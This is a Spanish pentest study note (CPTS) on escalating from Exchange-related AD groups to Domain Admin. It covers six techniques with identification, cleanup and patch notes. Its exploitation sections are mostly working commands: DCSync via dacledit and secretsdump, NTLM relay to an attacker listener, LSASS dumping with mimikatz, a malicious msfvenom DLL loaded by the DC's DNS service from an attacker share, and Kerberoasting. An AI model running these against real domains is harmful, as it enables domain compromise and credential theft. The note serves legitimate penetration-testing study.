---
titulo: "Exchange en AD: identificación y explotación"
tipo: técnica
certificacion: CPTS
area: Active Directory
fase: Escalada de privilegios
fecha: 2026-12-04
actualizado: 2026-12-09
resumen: "Cómo Exchange recibe permisos muy amplios en AD al instalarse. Seis técnicas que permiten escalada de privilegios a Domain Admin, y su estado tras los parches: por qué funciona, cómo identificarla, explotación manual, limpieza y parches."
tags: [Active Directory, Kerberos, Escalada de privilegios, DCSync, Exchange]
---

En **Active Directory**, cuando hablamos de **Exchange** (normalmente **Microsoft Exchange Server** o su versión en la nube, **Exchange Online**) es la plataforma de correo electrónico, calendario y colaboración de *Microsoft* que se apoya directamente en Active Directory para funcionar.

**Exchange** recibe permisos muy amplios en AD al instalarse, lo que proporciona a un atacante varios caminos hacia **Domain Admin** dependiendo de condiciones previas. A continuación se muestra una tabla con cada una de las técnicas, precondiciones necesarias, consecuencia de la explotación y el estado tras el parche.

| Técnica | Qué necesitas | Qué consigues | Estado tras parche |
| --- | --- | --- | --- |
| 1. EWP: WriteDacl en el dominio | Ser miembro de `Exchange Windows Permissions` (o poder añadirte) | Derechos de replicación → DCSync → compromiso total | Mitigado con las CU de feb 2019 (flag Inherit-Only). EWP sigue siendo objetivo contra usuarios no protegidos |
| 2. Organization Management | Ser miembro de `Organization Management` | Control total de la OU → te metes en EWP (técnica 1); además acceso a todos los buzones | El control de la OU es by-design; no se «parchea» |
| 3. Servidor Exchange comprometido | SYSTEM en un Exchange (ProxyShell, ProxyLogon…) | Su cuenta de equipo ya está en EWP + credenciales en LSASS | By-design. PrivExchange (relay) mitigado en 2019 |
| 4. DACL sobre DnsAdmins | Ser miembro de EWP o `Exchange Trusted Subsystem` | Te añades a `DnsAdmins` → cargas una DLL en el DC como SYSTEM | Mitigado con las CU de jun 2019 |
| 5. Public-Information → SPN | Ser miembro de `Exchange Enterprise Servers` o ETS | Escribes un SPN a una cuenta privilegiada → Kerberoasting dirigido | Mitigado con las CU de jun 2019 |
| 6. Public-Information → altSecurityIdentities | Ser miembro de `Exchange Enterprise Servers` o ETS | Mapeas un certificado a un usuario privilegiado → inicias sesión como él | Mitigado con las CU de jun 2019; además KB5014754 (enforcement en 2025) |

## Reconocimiento base

Antes de explotar nada, debemos percatarnos de si existe **Exchange**, qué versión, quién está en los grupos sensibles y quién tiene permisos abusables sobre ellos.

### Localizar los servidores Exchange

Para localizar los servidores Exchange basta con una sola query ya que el **SCP** de **Exchange** vive en la **Configuration partition**:

```bash
ldapsearch -x -H ldap://$DC_IP -D "$USR@$DOMAIN" -w $PASS \
  -b "CN=Configuration,$DOMAIN_DN" "(objectClass=msExchExchangeServer)" \
  cn serialNumber networkAddress
```

![Identificación de servidor exchange y version](./images/exchange4.png)

`serialNumber` te da la versión y el nivel de CU exactos, con eso sabremos si el entorno tiene las CU de febrero 2019 y junio 2019, es decir, qué técnicas podemos utilizar.

### Grupos de Exchange y sus miembros

Desde Linux podemos ver los grupos de **Exchange** y sus miembros:

```bash
nxc ldap $DC_IP -u $USR -p $PASS --groups | grep -i exchange
nxc ldap $DC_IP -u $USR -p $PASS --query "(memberOf=CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,$DOMAIN_DN)" ""
```

![Identificación de grupos Exchange](./images/exchange5.png)

Desde Windows:

```powershell
# ActiveDirectory
Get-ADGroupMember -Identity "Exchange Windows Permissions" -Recursive
Get-ADGroupMember -Identity "Organization Management" -Recursive
# PowerView
Get-DomainGroupMember -Identity "Exchange Trusted Subsystem" -Recurse   
```
Buscar cuentas de usuarios normales, cuentas de equipo que no sean de Exchange y grupos anidados.

### ACL clave y BloodHound

**BloodHound** es la forma más rápida de ver si los grupos de **Exchange** tienen aristas peligrosas y si alguien puede llegar a ellos.

Para ello podemos utilizar las siguientes consultas *Cypher*:

- ¿Qué tiene EWP sobre el objeto dominio? Aquí lo ideal es encontrar DCSync, WriteDacl, GenericAll

```cypher
MATCH p=(g:Group)-[r]->(d:Domain) WHERE g.name STARTS WITH 'EXCHANGE WINDOWS PERMISSIONS' RETURN p
```

![EWP con WriteDacl sobre el dominio](./images/exchange1.png)

- ¿Quién puede añadir miembros o escribir la DACL de EWP?

```cypher
MATCH p=(n)-[r:AddMember|GenericAll|GenericWrite|WriteDacl|WriteOwner|Owns]->(g:Group) WHERE g.name STARTS WITH 'EXCHANGE WINDOWS PERMISSIONS' RETURN p
```

![Objetos que tienen permiso para añadir miembros o escribir DACL sobre EWP](./images/exchange2.png)

- Camino desde los usuarios que controlamos hasta cualquier grupo de Exchange

```cypher
MATCH p=shortestPath((u:User {owned:true})-[*1..]->(g:Group)) WHERE g.name CONTAINS 'EXCHANGE' RETURN p
```

## Técnica 1: EWP -> WriteDacl en el dominio -> DCSync

Al preparar Exchange 2010/2013/2016 con `setup /PrepareAD` se colocan dos ACE sobre el objeto dominio para `Exchange Windows Permissions`, y a ambas les falta el flag `INHERIT_ONLY_ACE`. El resultado es que el WriteDacl no se limita a los usuarios hijos, sino que afecta a la propia raíz del dominio, es decir cualquier miembro de EWP puede reescribir la DACL del dominio y darse a sí mismo derechos de replicación (DCSync).

### Identificación

Podemos identificar si EWP conserva WriteDacl sobre la raíz del dominio manualmente con el siguiente comando:

```powershell
$ewp = (Get-ADGroup "Exchange Windows Permissions").SID
(Get-Acl "AD:$DOMAIN_DN").Access | Where-Object { $_.IdentityReference -match 'Exchange Windows Permissions' -and $_.ActiveDirectoryRights -match 'WriteDacl' } |
  Format-List IdentityReference,ActiveDirectoryRights,ObjectType,InheritanceType,InheritanceFlags
```

Es vulnerable si aparece `WriteDacl` y `InheritanceType` sale como `None` o `All`, es decir, sin restringirse a los descendientes.

![Identificación de explotación de técnica 1 en Windows](./images/exchange6.png)

O en **BloodHound**, si existe una arista `WriteDacl` (o `DCSync`/`GenericAll`) desde `EXCHANGE WINDOWS PERMISSIONS` hacia el nodo dominio:

![Confirmación de técnica 1 debido a permiso WriteDacl sobre el dominio desde Exchange Windows Permissions](./images/exchange3.png)

### Explotación

Partimos de un usuario llamado `Pepe Botella` perteneciente al grupo **Account Operators**.

1. Añadirte al grupo **EWP**, para ello necesitas tener permisos `AddMember`/`GenericAll`, por ejemplo vía **Account Operators**.

![Account Operators tiene permisos GenericAll sobre EWP](./images/exchange7.png)

Obtenemos el **DN** (**Distinguished Name**) del grupo **Exchange Windows Permissions**.

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' get object 'Exchange Windows Permissions' --attr distinguishedName
```

![Obtenemos el DN para usarlo posteriormente](./images/exchange8.png)

Añadimos el usuario `Pepe Botella` al grupo **EWP**

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' add groupMember 'CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL' 'CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL'
```

![Añadimos el usuario Pepe Botella al grupo EWP](./images/exchange9.png)

2. Usar el `WriteDacl` del grupo para dar al usuario `Pepe Botella` DCSync sobre el objeto dominio.

```bash
impacket-dacledit -action write -rights DCSync -principal 'Pepe Botella' -target-dn 'DC=INLANEFREIGHT,DC=LOCAL' inlanefreight.local/'Pepe Botella':'password1234!' -dc-ip 172.16.5.5
```

![DCSync otorgado exitosamente al usuario Pepe Botella](./images/exchange10.png)

3. Realizar DCSync

```bash
impacket-secretsdump -just-dc-user INLANEFREIGHT/Administrator inlanefreight.local/'Pepe Botella':'password1234!'@172.16.5.5
```

![DCSync realizado con éxito que devuelve claves y NTLM hash de Administrator del dominio](./images/exchange11.png)

### Limpieza

1. Quitar el ACE de DCSync que nos hemos concedido

```bash
impacket-dacledit -action remove -rights DCSync -principal 'Pepe Botella' -target-dn 'DC=INLANEFREIGHT,DC=LOCAL' inlanefreight.local/'Pepe Botella':'password1234!' -dc-ip 172.16.5.5
```
![Revocación de DCSync para el usuario Pepe Botella](./images/exchange12.png)

2. Eliminar el usuario del grupo **EWP**

```bash
bloodyAD --host 172.16.5.5 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' remove groupMember 'Exchange Windows Permissions' 'Pepe Botella'
```
![Eliminación exitosa del usuario Pepe Botella del grupo EWP](./images/exchange13.png)

### Notas del parche

Microsoft marcó esa ACE como "Inherit Only" en las CU de febrero de 2019, para que surta efecto hay que reejecutar `/PrepareAD` con la CU nueva. Aunque esté parcheado, EWP conserva WriteDacl sobre los usuarios no protegidos por AdminSDHolder, así que sigue siendo un grupo muy interesante.

## Técnica 2: Organization Management -> control de la OU -> EWP

**Organization Management** es el grupo de más rango de **Exchange**, son como los **Domain Admins** del correo. Su escalada parte de que tienen control total sobre la OU **Microsoft Exchange Security Groups**, donde está **EWP**. Con eso tiene la capacidad de cambiar los miembros de **EWP** y enlazar con la técnica 1. Además, tiene acceso a cualquier buzón.

### Identificación

En **BloodHound** ver si existe una arista `GenericAll`/`Owns` desde `ORGANIZATION MANAGEMENT` hacia la OU o directamente hacia `EXCHANGE WINDOWS PERMISSIONS`.

![Grupo Organization Management con permisos GenericAll sobre OU](./images/exchange14.png)

También se puede utilizar el siguiente comando para ver si existe control total sobre la OU que contiene los grupos de **Exchange**:

```powershell
$domainDN = (Get-ADDomain).DistinguishedName
$ou = "OU=Microsoft Exchange Security Groups,$domainDN"
(Get-Acl "AD:$ou").Access | Where-Object { $_.IdentityReference -match 'Organization Management' } | Format-List IdentityReference,ActiveDirectoryRights,AccessControlType
```

![Permisos que confirman el control total sobre la OU](./images/exchange15.png)

### Explotación

Partiendo de la base que tenemos el usuario `Pepe Botella` perteneciente al grupo **Account Operators** que tiene permiso `GenericAll` sobre el grupo **Organization Management**.

1. Añadimos el usuario `Pepe Botella` al grupo **Organization Management**

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' add groupMember 'CN=Organization Management,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL' 'CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL'
```

![Añadimos exitosamente el usuario al grupo Organization Management](./images/exchange16.png)

2. Añadir la cuenta al grupo **Exchange Windows Permissions** y seguir explotación de la técnica 1.

```bash
bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p 'password1234!' add groupMember 'CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL' 'CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL'
```

![Añadimos exitosamente el usuario al grupo EWP](./images/exchange17.png)

Aquí ya seguiríamos con la técnica 1.

#### Explotación adyacente - Acceso a buzones

Además, otra implicación que existe debido a la pertenencia al grupo **Organization Management**, es la capacidad de lectura de buzones de correo electrónico.

Desde la **Exchange Management Shell**:

```powershell
Add-MailboxPermission -Identity "ceo@example.com" -User $USR -AccessRights FullAccess -InheritanceType All
```

Luego lo abres vía OWA o lo exportas con New-MailboxExportRequest

Si no tienes la shell pero sí credenciales de alguien con estos derechos, *MailSniper* (`Invoke-GlobalMailSearch`, `Get-GlobalAddressList`) hace lo mismo desde fuera contra OWA/EWS.

### Limpieza

```powershell
Remove-MailboxPermission -Identity "ceo@example.com" -User $USR -AccessRights FullAccess -Confirm:$false
```

Y, si usaste la ruta a DA, deshaz la pertenencia a EWP y el ACE de DCSync como en la técnica 1.

### Notas del parche

El control de la OU es intencionado (Exchange necesita gestionar sus propios grupos), así que no hay "parche". La mitigación es el modelo de permisos dividido (AD split) y no meter administradores de sistemas en Organization Management por comodidad.

## Técnica 3: Servidor Exchange comprometido

Un **Exchange** suele escalar a **Domain Admin** de forma directa por dos motivos:

### Motivo 1 - La cuenta de equipo ya está en EWP

Si eres SYSTEM en el servidor, actúas en la red como su cuenta de equipo (`EXCH01$`), que cuelga de `Exchange Trusted Subsystem` y, a través de él, de **EWP**. Es decir, tienes directamente el **WriteDacl** de la técnica 1 sin tocar ningún grupo. Desde SYSTEM, lanzas **DCSync** autenticado como la cuenta de equipo:

```bash
impacket-secretsdump -just-dc-user krbtgt "$DOMAIN/EXCH01\$@$DC_IP" -hashes :<nthash>
```

#### PrivExchange (CVE-2019-0686 y CVE-2019-0724)

Esta vulnerabilidad explotaba justamente eso sin pisar el servidor, de manera que forzaba a **Exchange** a autenticarse contra tu máquina, abusando de la API push de EWS (`pushSubscribe`), y reenviaba, mediante relay, esa autenticación NTLM a un DC por LDAP, haciéndose pasar por `EXCH$` para usar su **WriteDacl** y darte **DCSync**.

```bash
impacket-ntlmrelayx -t ldap://$DC_IP --escalate-user $USR
```

```bash
python privexchange.py -ah $ATTACKER_IP $EXCH -u $USR -p $PASS -d $DOMAIN
```

Está mitigada desde las CU de febrero de 2019: Exchange deja de autenticarse con su cuenta de equipo en las notificaciones push y pierde ese WriteDacl (hay que reejecutar `/PrepareAD`). Además, la firma de LDAP y el channel binding cortan el relay. Aun así, se puede encontrar en entornos legacy.

### Motivo 2 - Credenciales en memoria

OWA/EWS/ActiveSync con auth básica o por formulario reciben la contraseña del usuario en claro y la usan para iniciar sesión en su nombre contra AD. Ese login deja las credenciales en *LSASS*. Con *SYSTEM* en el servidor:

- Con mimikatz:

```text
privilege::debug
sekurlsa::logonpasswords
``` 

- Con volcado LSASS y procesando offline con pypykatz:

```bash
pypykatz lsa minidump lsass.dmp
```

Con muchos usuarios entrando por OWA, más administradores por RDP al servidor, es muy probable obtener hashes NT (y contraseñas en claro si WDigest está activado).

### Obtención de SYSTEM en el Exchange

Para poder explotar esta técnica, el requisito imprescindible es obtener *SYSTEM* en el servidor **Exchange**. Si bien es cierto que no es algo común, existen vulnerabilidades del propio exchange, que en caso de no estar parcheadas, permite RCE como SYSTEM: **ProxyLogon** (CVE-2021-26855 + 27065) y **ProxyShell** (CVE-2021-34473 / 34523 / 31207).

### Limpieza

Borra webshells o artefactos que dejen ProxyLogon/ProxyShell, cualquier volcado de LSASS que subieras y las suscripciones EWS creadas. Documenta las cuentas cuyas credenciales quedaron expuestas para que el cliente las rote.

## Técnica 4: DACL sobre DnsAdmins

Sobre el grupo DnsAdmins hay tres ACE heredadas del objeto dominio, es decir, **EWP** puede escribir sus atributos `member` y `managedBy`, y `Exchange Trusted Subsystem` tiene `WriteDacl` sobre el grupo. Esto permite a un miembro de **EWP** añadirse a **DnsAdmins**, y/o a un miembro de **ETS** darse el permiso para añadirse posteriormente también. Además, sumado a que **DnsAdmins** permite, por diseño, cargar una DLL arbitraria en el servicio DNS del DC, que corre como *SYSTEM*. 

La cadena de explotación pasaría desde un grupo de **Exchange** a ejecución como *SYSTEM* en el DC.

### Identificación

Enumerar la **DACL** del grupo **DnsAdmins** buscando las ACE de **EWP**/**ETS**.

En BloodHound lo ves como aristas AddMember / WriteDacl / GenericWrite desde **EXCHANGE WINDOWS PERMISSIONS** o **EXCHANGE TRUSTED SUBSYSTEM** hacia el nodo **DNSADMINS**. Y para el salto final, **DnsAdmins** marcado como grupo con capacidad de cargar DLL en el DC.

### Explotación

1. Si es necesario, añadirse a **EWP** siguiendo los pasos de la técnica 1.

2. Añadirse al grupo **DnsAdmins** usando el WriteProp 'member' de **EWP**

```bash
bloodyAD -u $USR -p $PASS -d $DOMAIN --host $DC_IP add groupMember "DnsAdmins" "$USR"
```

3. Re-loguearse para refrescar el token

Con el usuario ya en **DnsAdmins**, se indica al servicio DNS del DC que cargue una DLL (la ruta UNC apunta a nuestro recurso) y se reinicia el servicio:

4. Generamos una DLL maliciosa, por ejemplo utilizando msfvenom

```bash
msfvenom -p windows/x64/exec CMD='net group "Domain Admins" '$USR' /add /domain' -f dll -o evil.dll
```

5. Registrar la DLL como server-level plugin del DNS

```powershell
dnscmd $DC_HOST /config /serverlevelplugindll \\$ATTACKER_IP\share\evil.dll
```

6. Reiniciar el servicio DNS para que cargue si tenemos permiso para ello, si no esperar a que se reinicie el servicio.


```powershell
sc.exe \\$DC_HOST stop dns
sc.exe \\$DC_HOST start dns
```

Al arrancar, `dns.exe` (SYSTEM en el DC) carga la DLL y ejecuta el payload comprometiendo de esta forma el DC.

### Limpieza

Para la limpieza hay que quitar la clave del plugin.

```powershell
dnscmd $DC_HOST /config /serverlevelplugindll ""
```

Volver a reiniciar el servicio DNS

```powershell
sc.exe \\$DC_HOST stop dns ; sc.exe \\$DC_HOST start dns
```

Y eliminar el usuario del grupo **DnsAdmins**

```powershell
Remove-ADGroupMember -Identity DnsAdmins -Members $USR -Confirm:$false
```

### Notas del parche

Mitigado en las CU de junio de 2019 (reejecutar /PrepareAD deniega o elimina esas ACE).

## Técnica 5: Public-Information -> SPN -> Kerberoasting

`Exchange Enterprise Servers` (EES) y `Exchange Trusted Subsystem` (ETS) tienen `WriteProperty` sobre el property set **Public-Information**, y ese conjunto incluye el atributo `servicePrincipalName`. Las ACE están tanto en el objeto dominio como en **AdminSDHolder**, así que alcanza incluso a las cuentas privilegiadas protegidas.

### Identificación

En la kali con impacket dacledit:

- ACE de ETS sobre el objeto dominio

```bash
impacket-dacledit -action read -principal "Exchange Trusted Subsystem" -target-dn "$DOMAIN_DN" "$DOMAIN/$USR:$PASS" -dc-ip $DC_IP
```

- ACE de ETS sobre AdminSDHolder

```bash
impacket-dacledit -action read -principal "Exchange Trusted Subsystem" -target-dn "CN=AdminSDHolder,CN=System,$DOMAIN_DN" "$DOMAIN/$USR:$PASS" -dc-ip $DC_IP
```

En la salida busca un ACE `ACCESS_ALLOWED_OBJECT` con **WriteProperty** y **Object type**: `e48d0154-...(Public-Information)`. Si -principal con el nombre no resuelve, usa el SID del grupo, que puedes obtener con `nxc ldap ... --groups`.

En BloodHound CE (reciente), buscar arista WriteSPN desde **EXCHANGE TRUSTED SUBSYSTEM** / **EXCHANGE ENTERPRISE SERVERS** hacia cuentas del dominio, es justo esta capacidad (escribir el SPN → kerberoasting dirigido).

### Explotación

1. Añadir un *SPN* a la cuenta objetivo, para ello necesitas el WriteProp de **EES**/**ETS**

```bash
bloodyAD -u $USR -p $PASS -d $DOMAIN --host $DC_IP set object "CN=AdminObjetivo,..." servicePrincipalName -v "fake/roast1"
```

Ojo: `set object` sustituye los SPN que ya tuviera la cuenta. Si tenía alguno, apúntalo antes y pásalo también (un `-v` por valor) para no romper sus servicios.

2. Pedir el TGS y volcarlo

```bash
impacket-GetUserSPNs "$DOMAIN/$USR:$PASS" -dc-ip $DC_IP -request-user AdminObjetivo -outputfile tgs.hash
```

3. Crackear offline

```bash
hashcat -m 13100 tgs.hash rockyou.txt
```

Si es posible fuerza RC4 (etype 23), ya que esos tickets se crackean mucho más rápido que los AES.

### Limpieza

Borrar los *SPN* que hemos añadido. Sin `-v`, bloodyAD borra el atributo; si la cuenta tenía SPN propios, vuelve a ponerlos con `-v`.

```bash
bloodyAD -u $USR -p $PASS -d $DOMAIN --host $DC_IP set object "CN=AdminObjetivo,..." servicePrincipalName
```

### Notas del parche

Fue mitigado en las CU de junio de 2019 (/PrepareAD deniega/elimina las ACE). La defensa de fondo es contraseñas largas y aleatorias en las cuentas sensibles, de esta forma, aunque alguien escriba el *SPN*, una password fuerte no se craquea.

## Técnica 6: Public-Information -> altSecurityIdentities

Similar a la técnica 5, donde **EES** y **ETS** tienen `WriteProperty` sobre el property set Public-Information, que además del SPN incluye `altSecurityIdentities`. Este atributo sirve para mapear un certificado a una cuenta. Si se puede escribir sobre una cuenta privilegiada, se le asocia un certificado controlado por el atacante y se inicia sesión como dicha cuenta vía PKINIT.

Para ello es necesario que el dominio use logon con smart card o tenga CAs en el contenedor NTAuth (PKINIT). También, controlar un certificado con su clave privada, emitida por una CA de confianza del bosque. Finalmente, ser miembro de **ETS** o **EES**.

### Identificación

1. Confirmación de escritura sobre `altSecurityIdentities` al igual que en la técnica 5.

- ACE de ETS sobre el objeto dominio

```bash
impacket-dacledit -action read -principal "Exchange Trusted Subsystem" -target-dn "$DOMAIN_DN" "$DOMAIN/$USR:$PASS" -dc-ip $DC_IP
```

- ACE de ETS sobre AdminSDHolder

```bash
impacket-dacledit -action read -principal "Exchange Trusted Subsystem" -target-dn "CN=AdminSDHolder,CN=System,$DOMAIN_DN" "$DOMAIN/$USR:$PASS" -dc-ip $DC_IP
```

2. Validación de la PKI operativa (CA en NTAuth + plantilla que se pueda enrolar).

```bash
certipy find -u "$USR@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -stdout
```

Busca en la salida: que hay una CA empresarial y que su certificado está en el almacén NTAuth (es lo que habilita PKINIT), y al menos una plantilla enrolable que permita Client Authentication (la User por defecto sirve). Añade -vulnerable para que destaque plantillas abusables.

3. ¿Algo ya mapeado en cuentas sensibles? (y si EES/ETS pueden escribirlo)

- En linux:

```bash
ldapsearch -x -H ldap://$DC_IP -D "$USR@$DOMAIN" -w "$PASS" -b "$DOMAIN_DN" "(samaccountname=da-admin)" altSecurityIdentities
```

- En Windows:

```powershell
Get-ADUser da-admin -Properties altSecurityIdentities | Select-Object -Expand altSecurityIdentities
```

### Explotación

Los formatos de mapeo (de más débil a más fuerte, relevante por KB5014754) son del tipo:

```
X509:<I>DC=local,DC=lab,CN=LAB-CA<S>CN=testuser   ← issuer + subject (débil)
X509:<SKI>b2a4...                                  ← Subject Key Identifier
X509:<SHA1-PUKEY>9f3b...                           ← hash de la clave pública (fuerte)
X509:<I>...<SR>0a1b...                             ← issuer + número de serie invertido (fuerte)
```

1. Escribir el mapeo con **WriteProp** de **EES**/**ETS**. Con el enforcement de KB5014754 un mapeo débil (emisor + asunto) ya no autentica, así que se usa uno fuerte: emisor + número de serie de tu certificado, con los bytes al revés.

```bash
# Número de serie de attacker.crt (el certificado de attacker.pfx) con los bytes al revés
SERIE=$(openssl x509 -in attacker.crt -noout -serial | cut -d= -f2 | fold -w2 | tac | tr -d '\n')
bloodyAD -u $USR -p $PASS -d $DOMAIN --host $DC_IP set object "CN=Administrator,CN=Users,$DOMAIN_DN" altSecurityIdentities -v "X509:<I>DC=local,DC=lab,CN=LAB-CA<SR>$SERIE"
```

Igual que con los SPN, `set object` sustituye los mapeos que ya hubiera.

2. Autenticarte como la cuenta objetivo con tu cert (PKINIT → TGT) y sacar su hash

```bash
certipy auth -pfx attacker.pfx -username administrator -domain $DOMAIN -dc-ip $DC_IP
```

### Limpieza

Borrar el mapeo que añadiste (sin `-v`, bloodyAD borra el atributo; si había mapeos propios, vuelve a ponerlos con `-v`)

```bash
bloodyAD -u $USR -p $PASS -d $DOMAIN --host $DC_IP set object "CN=Administrator,CN=Users,$DOMAIN_DN" altSecurityIdentities
```

Y deshacer la pertenencia a ETS/EES en caso de haberse añadido.

### Notas del parche

No tiene un parche propio: la defensa es desplegar Exchange en modo Split Permissions. Ahora bien, como viaja sobre las mismas ACE de Public-Information que la técnica 5, el /PrepareAD de junio de 2019 que deniega esas ACE también la corta.

KB5014754 (mapeos «fuertes») la complica, pero no la elimina: con el enforcement, obligatorio desde septiembre de 2025, los mapeos débiles (emisor + asunto, solo asunto o correo) ya no sirven para autenticar, pero uno fuerte de un certificado tuyo (emisor + número de serie, SKI o hash de la clave pública) sí. SpecterOps documenta este abuso como ESC14. Comprueba en qué modo están los DC (StrongCertificateBindingEnforcement).